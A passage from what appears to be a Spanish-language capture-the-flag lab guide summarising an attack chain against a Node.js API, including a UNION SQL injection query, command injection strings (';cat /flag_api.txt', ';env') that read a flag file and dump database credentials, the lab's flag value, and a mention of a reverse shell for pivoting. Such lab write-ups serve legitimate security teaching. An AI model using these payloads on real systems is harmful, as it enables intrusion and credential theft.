    GET /api/employees/1..10
    →  datos de todos los empleados (salario, RUT, teléfono)

[5] SQL Injection
    GET /api/employees/search?q=' UNION SELECT ... FROM api_usuarios
    →  passwords en texto plano de todos los usuarios de la API

[6] Command Injection  ← FLAG aquí
    GET /api/admin/ping?host=;cat /flag_api.txt
    →  FLAG{F6_API_N0D3_CMD_1NJ3CT10N_CFT2026}

[7] Post-explotación
    GET /api/admin/ping?host=;env
    →  DB_PASS=root_compromised_pass  (credenciales de MySQL)

[8] Pivoting
    Reverse shell Node.js → sesión en 10.50.20.15
    →  acceso completo a red corporativa (10.50.20.0/24)
```

---

*Guía elaborada para uso exclusivo en el entorno de laboratorio controlado de CFT Valparaíso 2026.*
*Todas las técnicas documentadas aquí son para fines educativos. No aplicar fuera del entorno autorizado.*
